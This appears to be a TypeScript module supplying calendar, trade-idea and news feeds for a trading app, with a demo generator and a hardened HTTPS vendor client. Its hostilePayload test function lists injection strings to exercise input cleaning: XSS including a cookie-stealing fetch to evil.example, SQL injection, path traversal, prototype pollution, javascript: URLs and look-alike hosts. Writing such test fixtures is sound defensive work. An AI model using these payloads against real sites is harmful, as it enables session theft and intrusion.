/**
 * Where calendar, analysis and news come from. Every provider returns UNKNOWN json: content.ts checks it.
 *
 *  - DemoInsightProvider: made-up but realistic test content (development only). Modes for testing:
 *    ok | down | slow | hostile (sends injection payloads, so the cleaning can be seen working).
 *  - HttpInsightProvider: a real vendor over HTTPS. Timeout, no redirects, JSON only, size cap.
 *    Expected JSON per endpoint (/calendar, /views, /news): an array or { items: [...] } of the shapes
 *    in content.ts. An adapter for a vendor with another format maps it to these fields.
 */
import { createHash } from 'node:crypto';
import { INSTRUMENTS, pointsToDecimal } from '@helogen/accounts';

export type Feed = 'calendar' | 'views' | 'news';
export interface InsightProvider { readonly name: string; fetch(feed: Feed): Promise<unknown> }

/* ---------------- demo ---------------- */
export type DemoInsightMode = 'ok' | 'down' | 'slow' | 'hostile';

const COUNTRIES = [
  { c: 'US', cur: 'USD' }, { c: 'EU', cur: 'EUR' }, { c: 'GB', cur: 'GBP' }, { c: 'JP', cur: 'JPY' },
  { c: 'CN', cur: 'CNY' }, { c: 'AU', cur: 'AUD' }, { c: 'CA', cur: 'CAD' }, { c: 'CH', cur: 'CHF' }, { c: 'IN', cur: 'INR' },
] as const;
const EVENTS = [
  { t: 'Interest rate decision', imp: 'high', unit: '%', base: 4.5, step: 0.25 },
  { t: 'Consumer prices (CPI) y/y', imp: 'high', unit: '%', base: 2.8, step: 0.1 },
  { t: 'Non-farm payrolls', imp: 'high', unit: 'K', base: 180, step: 15 },
  { t: 'Unemployment rate', imp: 'medium', unit: '%', base: 4.1, step: 0.1 },
  { t: 'GDP q/q', imp: 'high', unit: '%', base: 0.5, step: 0.1 },
  { t: 'Retail sales m/m', imp: 'medium', unit: '%', base: 0.3, step: 0.2 },
  { t: 'Manufacturing PMI', imp: 'medium', unit: '', base: 50.5, step: 0.6 },
  { t: 'Services PMI', imp: 'low', unit: '', base: 51.2, step: 0.5 },
  { t: 'Trade balance', imp: 'low', unit: 'B', base: -12.4, step: 1.3 },
  { t: 'Central bank speech', imp: 'low', unit: null, base: 0, step: 0 },
] as const;

export class DemoInsightProvider implements InsightProvider {
  readonly name = 'demo';
  constructor(private readonly opts: { seed?: string; now?: () => number; mode?: () => DemoInsightMode; slowMs?: number } = {}) {}
  private r(...k: (string | number)[]): number {
    return createHash('sha256').update(`${this.opts.seed ?? 'helogen'}:${k.join(':')}`).digest().readUInt32BE(0) / 0xffffffff;
  }
  async fetch(feed: Feed): Promise<unknown> {
    const mode = this.opts.mode?.() ?? 'ok';
    if (mode === 'down') throw new Error('demo insight provider down');
    if (mode === 'slow') await new Promise((res) => setTimeout(res, this.opts.slowMs ?? 10_000));
    const now = this.opts.now?.() ?? Date.now();
    if (mode === 'hostile') return hostilePayload(feed, now);
    return feed === 'calendar' ? this.calendar(now) : feed === 'views' ? this.views(now) : this.news(now);
  }

  private calendar(now: number) {
    const day0 = Math.floor(now / 86_400_000) - 7;
    const out: Record<string, unknown>[] = [];
    const fmt = (v: number, unit: string) => `${v.toFixed(unit === 'K' ? 0 : 1)}${unit}`;
    for (let d = 0; d < 28; d++) {
      const day = day0 + d;
      const dow = new Date(day * 86_400_000).getUTCDay();
      if (dow === 0 || dow === 6) continue; // no releases at weekends
      const count = 4 + Math.floor(this.r('n', day) * 6);
      for (let i = 0; i < count; i++) {
        const c = COUNTRIES[Math.floor(this.r('c', day, i) * COUNTRIES.length)]!;
        const e = EVENTS[Math.floor(this.r('e', day, i) * EVENTS.length)]!;
        const time = day * 86_400_000 + (6 + Math.floor(this.r('h', day, i) * 13)) * 3_600_000 + (this.r('m', day, i) > 0.5 ? 1_800_000 : 0);
        const v = (k: string) => e.base + Math.round((this.r(k, day, i) - 0.5) * 4) * e.step;
        out.push({
          id: `cal-${day}-${i}`, time: new Date(time).toISOString(), country: c.c, currency: c.cur, title: e.t, importance: e.imp,
          actual: e.unit !== null && time <= now ? fmt(v('a'), e.unit) : null,
          forecast: e.unit !== null ? fmt(v('f'), e.unit) : null,
          previous: e.unit !== null ? fmt(v('p'), e.unit) : null,
        });
      }
    }
    return out;
  }

  private views(now: number) {
    const day = Math.floor(now / 86_400_000);
    return INSTRUMENTS.map((inst, i) => {
      const dir = this.r('dir', day, inst.symbol);
      const direction = dir < 0.42 ? 'buy' : dir < 0.84 ? 'sell' : 'neutral';
      const unit = inst.volatility * 12;
      const mid = inst.startMid + Math.round((this.r('mid', day, inst.symbol) - 0.5) * unit * 4);
      const p = (off: number) => pointsToDecimal(Math.max(1, mid + off * unit), inst.digits);
      const up = direction !== 'sell';
      const verb = direction === 'buy' ? 'rise' : direction === 'sell' ? 'fall' : 'move sideways';
      return {
        id: `view-${day}-${inst.symbol}`, symbol: inst.symbol, direction, horizon: (['intraday', 'short', 'medium'] as const)[i % 3],
        title: `${inst.name}: we expect the price to ${verb}`,
        summary: direction === 'neutral'
          ? `${inst.symbol} is trading in a range between ${p(-2)} and ${p(2)}. We wait for a clear break before taking a side.`
          : `As long as ${inst.symbol} stays ${up ? 'above' : 'below'} ${p(up ? -2 : 2)}, we expect a ${verb} towards ${p(up ? 3 : -3)} and then ${p(up ? 5 : -5)}.`,
        entry: p(0), targets: direction === 'neutral' ? [] : [p(up ? 3 : -3), p(up ? 5 : -5)], stop: direction === 'neutral' ? null : p(up ? -2 : 2),
        support: [p(-2), p(-4)], resistance: [p(2), p(4)],
        publishedAt: new Date(day * 86_400_000 + 5 * 3_600_000).toISOString(),
      };
    });
  }

  private news(now: number) {
    const HEAD = [
      ['EURUSD', 'Euro steadies as traders wait for the central bank decision'],
      ['XAUUSD', 'Gold holds gains as the dollar softens'],
      ['USDJPY', 'Yen weakens after strong US jobs data'],
      ['BTCUSD', 'Bitcoin swings in thin weekend trading'],
      ['USOIL', 'Oil slips on higher stockpiles'],
      ['GBPUSD', 'Pound rises after better-than-expected retail sales'],
    ] as const;
    const out: Record<string, unknown>[] = [];
    for (let k = 0; k < 18; k++) {
      const [sym, title] = HEAD[k % HEAD.length]!;
      const at = now - k * 3 * 3_600_000 - Math.floor(this.r('t', k) * 3_600_000);
      out.push({
        id: `news-${Math.floor(at / 60_000)}-${k}`, title, source: 'Helogen test news', symbols: [sym],
        summary: 'Test article for development. Real news arrives from the news provider in production.',
        url: `https://news.example.com/articles/${sym.toLowerCase()}-${k}`, publishedAt: new Date(at).toISOString(),
      });
    }
    return out;
  }
}

/** Attack strings a broken or compromised provider could send. Used by tests and by INSIGHT_DEMO_MODE=hostile. */
export function hostilePayload(feed: Feed, now: number): unknown {
  const t = new Date(now - 3_600_000).toISOString();
  const nasty = [
    '<script>alert(document.cookie)</script>Rates unchanged',
    '<img src=x onerror="fetch(`https://evil.example/`+document.cookie)">Jobs data',
    '&lt;script&gt;alert(1)&lt;/script&gt;Dollar firm',
    'Gold \u202Eedis yaw gnorw\u202C rally',
    "'; DROP TABLE users; --",
    '<svg/onload=alert(1)>',
    '<a href="javascript:alert(1)">click</a> Oil',
    'x'.repeat(200_000),
    '{{constructor.constructor("alert(1)")()}}',
    '=HYPERLINK("https://evil.example","Click")',
  ];
  const proto = JSON.parse('{"__proto__": {"polluted": true}, "constructor": {"prototype": {"polluted": true}}}');
  if (feed === 'calendar') {
    return [
      ...nasty.map((title, i) => ({ id: `h${i}`, time: t, country: 'US', currency: 'USD', title, importance: 'high', actual: '<b>3%</b>', forecast: 'javascript:alert(1)', previous: '1e309' })),
      { ...proto, id: 'proto', time: t, country: 'US', currency: 'USD', title: 'Prototype test', importance: 'low' },
      { id: 'badtime', time: 'tomorrow', country: 'US', currency: 'USD', title: 'Bad time', importance: 'low' },
      { id: 'badcountry', time: t, country: '<x>', currency: 'USD', title: 'Bad country', importance: 'low' },
      { id: 'obj', time: t, country: 'US', currency: 'USD', title: { toString: 'x' }, importance: 'low' },
    ];
  }
  if (feed === 'views') {
    return [
      ...nasty.map((title, i) => ({ id: `h${i}`, symbol: 'EURUSD', direction: 'buy', title, summary: title, entry: '1.08;DROP', targets: ['1.09', '<1>', -5], stop: 'NaN', publishedAt: t })),
      { id: 'sym', symbol: '../../etc/passwd', direction: 'buy', title: 'x', summary: 'x', publishedAt: t },
      { ...proto, id: 'proto', symbol: 'GBPUSD', direction: 'sell', title: 'Prototype test', summary: 'ok', publishedAt: t },
    ];
  }
  return [
    ...nasty.map((title, i) => ({ id: `h${i}`, title, source: '<b>Wire</b>', summary: title, url: 'javascript:alert(1)', publishedAt: t, symbols: ['EURUSD', '<script>'] })),
    { id: 'data', title: 'Data link', source: 'Wire', url: 'data:text/html,<script>alert(1)</script>', publishedAt: t },
    { id: 'creds', title: 'Credential link', source: 'Wire', url: 'https://user:pass@news.example.com/x', publishedAt: t },
    { id: 'other', title: 'Other host', source: 'Wire', url: 'https://evil.example/phish', publishedAt: t },
    { id: 'lookalike', title: 'Look-alike host', source: 'Wire', url: 'https://news.example.com.evil.example/x', publishedAt: t },
    { ...proto, id: 'proto', title: 'Prototype test', source: 'Wire', publishedAt: t },
  ];
}

/* ---------------- real vendor over HTTPS ---------------- */
export interface HttpProviderOptions {
  baseUrl: string;
  apiKey?: string;
  timeoutMs?: number;
  maxBytes?: number;
  fetchImpl?: typeof fetch;
}

export class HttpInsightProvider implements InsightProvider {
  readonly name: string;
  private readonly base: URL;
  constructor(private readonly opts: HttpProviderOptions) {
    this.base = new URL(opts.baseUrl.endsWith('/') ? opts.baseUrl : `${opts.baseUrl}/`);
    if (this.base.protocol !== 'https:' && !['localhost', '127.0.0.1'].includes(this.base.hostname)) throw new Error('insight provider must use https');
    this.name = this.base.hostname;
  }
  async fetch(feed: Feed): Promise<unknown> {
    const f = this.opts.fetchImpl ?? fetch;
    const max = this.opts.maxBytes ?? 2_000_000;
    const res = await f(new URL(feed, this.base), {
      method: 'GET', redirect: 'error', cache: 'no-store',
      headers: { accept: 'application/json', ...(this.opts.apiKey ? { authorization: `Bearer ${this.opts.apiKey}` } : {}) },
      signal: AbortSignal.timeout(this.opts.timeoutMs ?? 4_000),
    });
    if (!res.ok) throw new Error(`provider answered ${res.status}`);
    if (!/^application\/(?:[\w.+-]*\+)?json\b/i.test(res.headers.get('content-type') ?? '')) throw new Error('provider did not send JSON');
    const declared = Number(res.headers.get('content-length') ?? '0');
    if (declared > max) throw new Error('provider answer too large');
    if (!res.body) throw new Error('empty answer');
    const reader = res.body.getReader();
    const chunks: Uint8Array[] = [];
    let size = 0;
    for (;;) {
      const { done, value } = await reader.read();
      if (done) break;
      size += value.byteLength;
      if (size > max) { await reader.cancel(); throw new Error('provider answer too large'); }
      chunks.push(value);
    }
    return JSON.parse(Buffer.concat(chunks).toString('utf8'));
  }
}
